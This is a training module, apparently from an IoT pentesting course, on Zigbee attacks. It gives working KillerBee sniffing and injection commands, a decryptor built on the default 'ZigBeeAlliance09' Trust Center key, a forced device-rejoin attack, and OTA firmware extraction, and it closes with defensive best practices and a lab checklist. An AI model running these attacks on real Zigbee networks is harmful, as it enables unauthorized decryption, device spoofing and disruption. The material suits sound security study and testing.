# Zigbee Protocol Attacks

## Learning Objectives
- Understand Zigbee network architecture, addressing, and security model
- Perform Zigbee network discovery and device enumeration
- Sniff and decrypt Zigbee traffic
- Exploit Zigbee key exchange and trust center vulnerabilities
- Perform replay, injection, and firmware attacks on Zigbee devices

## 1. Zigbee Architecture

### 1.1 Zigbee Network Topology
```
Zigbee Network Types:
┌─────────────────────────────────────────┐
│           Star Topology                  │
│                                          │
│     End Device ──── Coordinator          │
│     End Device ──┘       │               │
│     End Device ──────────┘               │
└─────────────────────────────────────────┘

┌─────────────────────────────────────────┐
│           Mesh Topology                  │
│                                          │
│  End Device ── Router ── Coordinator     │
│       │           │          │           │
│  End Device ── Router ── Router          │
│                   │                      │
│              End Device                  │
└─────────────────────────────────────────┘

Device Types:
- Coordinator: Forms network, manages keys (1 per network)
- Router: Relays messages, extends range
- End Device: Sensors/actuators, sleeps to save power

Zigbee Channels: 11-26 (2.4 GHz band)
PAN ID: 16-bit network identifier
Extended PAN ID: 64-bit unique identifier
```

### 1.2 Zigbee Security Model
```
Zigbee Security Keys:
┌──────────────────────────────────────────────┐
│ Key Type        │ Purpose                     │
├──────────────────────────────────────────────┤
│ Network Key     │ Encrypts all network traffic │
│ Link Key        │ End-to-end encryption        │
│ Trust Center    │ Manages key distribution      │
│   Link Key      │                              │
│ Install Code    │ Pre-shared for secure join    │
│ Transport Key   │ Encrypts key delivery         │
└──────────────────────────────────────────────┘

Default Trust Center Link Key (well-known):
"ZigBeeAlliance09" = 5A:69:67:42:65:65:41:6C:6C:69:61:6E:63:65:30:39

This is the KEY vulnerability - most Zigbee networks use this
default key during device joining, allowing sniffing of the
network key exchange.
```

## 2. Zigbee Reconnaissance

### 2.1 Hardware Requirements
```bash
# Recommended Zigbee hardware:
# 1. Texas Instruments CC2531 USB dongle (~$10)
#    - Cheapest option, supports sniffing
# 2. Atmel RZUSBstick (RZUSBSTICK)
#    - Works with KillerBee
# 3. ApiMote (apimote.com)
#    - Purpose-built for Zigbee pentesting
# 4. HackRF One + GNU Radio
#    - SDR-based, most flexible

# Flash CC2531 with sniffer firmware
# Download CC debugger or use Raspberry Pi
git clone https://github.com/jmichault/flash_cc2531.git
cd flash_cc2531
make
sudo ./cc_chipid  # Verify dongle detected
sudo ./cc_erase
sudo ./cc_write sniffer_fw_cc2531.hex
```

### 2.2 Network Discovery
```bash
# Using KillerBee framework
# Install KillerBee
pip install killerbee

# Scan all Zigbee channels for networks
zbstumbler

# Detailed network discovery
zbstumbler -v -c 11-26

# Using Wireshark with Zigbee dissector
# Start capture on CC2531
sudo whsniff -c 15 | wireshark -k -i -

# Using zigbee-shepherd for active scanning
npm install zigbee-shepherd
node -e "
const Shepherd = require('zigbee-shepherd');
const shepherd = new Shepherd('/dev/ttyACM0');
shepherd.start(function(err) {
    if (!err) shepherd.permitJoin(60);
});
shepherd.on('ind', function(msg) {
    console.log('Device found:', JSON.stringify(msg));
});
"
```

### 2.3 Channel Scanning
```python
#!/usr/bin/env python3
"""Scan all Zigbee channels for active networks"""

from killerbee import KillerBee
import time

class ZigbeeScanner:
    def __init__(self):
        self.kb = KillerBee()
        self.networks = []

    def scan_all_channels(self, duration_per_channel=5):
        """Scan channels 11-26 for Zigbee networks"""
        print("[*] Scanning all Zigbee channels...")

        for channel in range(11, 27):
            print(f"\n[*] Channel {channel}:")
            self.kb.set_channel(channel)
            self.kb.sniffer_on()

            start = time.time()
            beacons = set()

            while time.time() - start < duration_per_channel:
                try:
                    packet = self.kb.pnext(timeout=1)
                    if packet:
                        # Parse for beacon frames
                        raw = packet[0]
                        if len(raw) > 10:
                            frame_type = raw[0] & 0x07
                            if frame_type == 0:  # Beacon frame
                                pan_id = raw[3] | (raw[4] << 8)
                                if pan_id not in beacons:
                                    beacons.add(pan_id)
                                    print(f"  [+] Network found: PAN ID 0x{pan_id:04x}")
                                    self.networks.append({
                                        "channel": channel,
                                        "pan_id": f"0x{pan_id:04x}",
                                    })
                except Exception:
                    pass

            self.kb.sniffer_off()

        return self.networks

    def close(self):
        self.kb.close()

scanner = ZigbeeScanner()
networks = scanner.scan_all_channels()
print(f"\n[*] Total networks found: {len(networks)}")
for n in networks:
    print(f"  Channel {n['channel']}: PAN {n['pan_id']}")
scanner.close()
```

## 3. Zigbee Traffic Sniffing & Decryption

### 3.1 Capturing Zigbee Traffic
```bash
# Capture on specific channel
zbdump -c 15 -w zigbee_capture.pcap

# Real-time capture with Wireshark
sudo whsniff -c 15 | wireshark -k -i -

# Using zbwireshark for seamless integration
zbwireshark -c 15

# Capture with KillerBee and decode
python3 -c "
from killerbee import KillerBee
kb = KillerBee()
kb.set_channel(15)
kb.sniffer_on()
for i in range(1000):
    pkt = kb.pnext(timeout=2)
    if pkt:
        print(f'Packet {i}: {pkt[0].hex()}')
kb.sniffer_off()
kb.close()
"
```

### 3.2 Decrypting Zigbee Traffic
```bash
# Wireshark Zigbee decryption setup:
# Edit > Preferences > Protocols > ZigBee
# Add the well-known Trust Center Link Key:
# 5A:69:67:42:65:65:41:6C:6C:69:61:6E:63:65:30:39

# If you capture the network key during device join:
# The network key is encrypted with the TC Link Key
# Wireshark will auto-decrypt if you have the TC Link Key

# Common default network keys to try:
# 00:00:00:00:00:00:00:00:00:00:00:00:00:00:00:00 (null key)
# 01:03:05:07:09:0B:0D:0F:00:02:04:06:08:0A:0C:0D (Philips Hue default)
```

```python
#!/usr/bin/env python3
"""Decrypt Zigbee network traffic"""

from Crypto.Cipher import AES
import struct

class ZigbeeDecryptor:
    # Well-known Trust Center Link Key
    TC_LINK_KEY = bytes.fromhex("5A6967426565416C6C69616E63653039")

    def __init__(self, network_key=None):
        self.network_key = network_key

    def decrypt_transport_key(self, encrypted_key_frame):
        """
        Decrypt the network key from a Transport Key frame.
        During device joining, the coordinator sends the network key
        encrypted with the Trust Center Link Key.
        """
        # Extract encrypted key and nonce from frame
        # The nonce is constructed from source address + frame counter + security level
        cipher = AES.new(self.TC_LINK_KEY, AES.MODE_CCM,
                        nonce=encrypted_key_frame["nonce"],
                        mac_len=4)
        cipher.update(encrypted_key_frame["auth_data"])
        try:
            network_key = cipher.decrypt_and_verify(
                encrypted_key_frame["ciphertext"],
                encrypted_key_frame["mic"]
            )
            print(f"[+] Network key decrypted: {network_key.hex()}")
            self.network_key = network_key
            return network_key
        except ValueError:
            print("[-] Decryption failed - wrong key or corrupted frame")
            return None

    def decrypt_frame(self, encrypted_frame, frame_counter, source_addr):
        """Decrypt a Zigbee NWK frame using the network key"""
        if not self.network_key:
            print("[-] No network key available")
            return None

        # Construct nonce: source_address(8) + frame_counter(4) + security_level(1)
        nonce = struct.pack("<Q", source_addr) + \
                struct.pack("<I", frame_counter) + \
                struct.pack("B", 0x05)  # Security level 5 (ENC-MIC-32)

        cipher = AES.new(self.network_key, AES.MODE_CCM, nonce=nonce, mac_len=4)
        try:
            plaintext = cipher.decrypt(encrypted_frame)
            return plaintext
        except Exception as e:
            print(f"[-] Frame decryption failed: {e}")
            return None

# Usage
decryptor = ZigbeeDecryptor()
# If you captured the key exchange during device join,
# the network key can be extracted automatically
```

## 4. Zigbee Exploitation

### 4.1 Key Sniffing During Device Join
```
Attack Flow - Capturing Network Key:
1. Wait for (or force) a device to join the network
2. The coordinator sends the Network Key encrypted with TC Link Key
3. Since TC Link Key is well-known, decrypt to get Network Key
4. Now all network traffic can be decrypted

┌─────────┐              ┌─────────────┐              ┌──────────┐
│New Device│              │ Coordinator │              │ Attacker │
└────┬─────┘              └──────┬──────┘              └────┬─────┘
     │                           │                          │
     │  Association Request      │                          │
     │─────────────────────────>│                          │
     │                           │                    Sniffing...
     │  Association Response     │                          │
     │<─────────────────────────│                          │
     │                           │                          │
     │  Transport Key (NWK Key)  │                          │
     │  Encrypted with TC Key    │                          │
     │<─────────────────────────│  ─── Captured! ──────────│
     │                           │     Decrypt with known   │
     │                           │     TC Link Key          │
     │  Device Announce          │                          │
     │─────────────────────────>│                          │
```

### 4.2 Injection Attacks
```bash
# Using KillerBee for packet injection
# Replay captured packets
zbreplay -r captured.pcap -c 15

# Inject custom Zigbee frames
python3 -c "
from killerbee import KillerBee, scapy_extensions
from scapy.all import *

kb = KillerBee()
kb.set_channel(15)

# Craft a Zigbee beacon request
frame = Dot15d4(fcf_frametype=3) / \
        Dot15d4Cmd(cmd_id=7)  # Beacon request

kb.inject(bytes(frame))
print('[*] Beacon request injected')
kb.close()
"

# Network rejoin attack - force device to rejoin
# This can trigger key re-exchange (sniffable)
python3 -c "
from killerbee import KillerBee
kb = KillerBee()
kb.set_channel(15)

# Craft a network leave command (spoofed from coordinator)
# This forces the target device to leave and rejoin
leave_frame = bytes.fromhex('YOUR_CRAFTED_LEAVE_FRAME')
kb.inject(leave_frame)
kb.close()
"
```

### 4.3 Zigbee Device Firmware Attacks
```bash
# Many Zigbee devices support OTA firmware updates
# These can be intercepted and modified

# Capture OTA update traffic
zbdump -c 15 -w ota_capture.pcap

# Extract firmware image from captured OTA
# Zigbee OTA uses Image Block Request/Response
tshark -r ota_capture.pcap -Y "zbee_zcl_general.ota" \
  -T fields -e zbee_zcl_general.ota.image.data > firmware.bin

# Analyze extracted firmware
binwalk firmware.bin
strings firmware.bin | grep -i "password\|key\|secret"
```

## 5. Zigbee Security Assessment Tools

### 5.1 Z3Sec - Zigbee Security Testing
```bash
# Install Z3Sec
git clone https://github.com/IoTsec/Z3sec.git
cd Z3sec
pip install -r requirements.txt

# Network scanning
python3 z3sec.py scan -c 11-26

# Security assessment
python3 z3sec.py assess -c 15 -p 0x1234

# Key extraction attempt
python3 z3sec.py sniff-keys -c 15 -d 300
```

### 5.2 Securing Against Zigbee Attacks
```
Zigbee Security Best Practices:
1. Use Install Codes for device joining (not default TC key)
2. Disable permit-join when not adding devices
3. Use Zigbee 3.0 with Distributed Security
4. Monitor for unexpected device joins
5. Implement application-layer encryption
6. Regularly rotate network keys
7. Use certified Zigbee devices
8. Segment Zigbee networks from critical systems
```

## 6. Hands-On Lab: Zigbee Network Attack

### Exercise Checklist
1. Set up Zigbee sniffer (CC2531 or KillerBee compatible)
2. Scan all channels and identify active networks
3. Capture traffic and identify device types
4. Force a device rejoin and capture key exchange
5. Decrypt network traffic using captured key
6. Inject spoofed Zigbee frames
7. Test OTA update security
8. Document all findings

## Summary
- Zigbee's default Trust Center Link Key is well-known, enabling key sniffing
- Network key capture during device join is the primary attack vector
- KillerBee framework provides comprehensive Zigbee testing capabilities
- Packet injection and replay attacks are effective
- OTA firmware updates can be intercepted and potentially modified
- Zigbee 3.0 with Install Codes significantly improves security

---
*Next: [LoRaWAN Security](lorawan-security.md)*
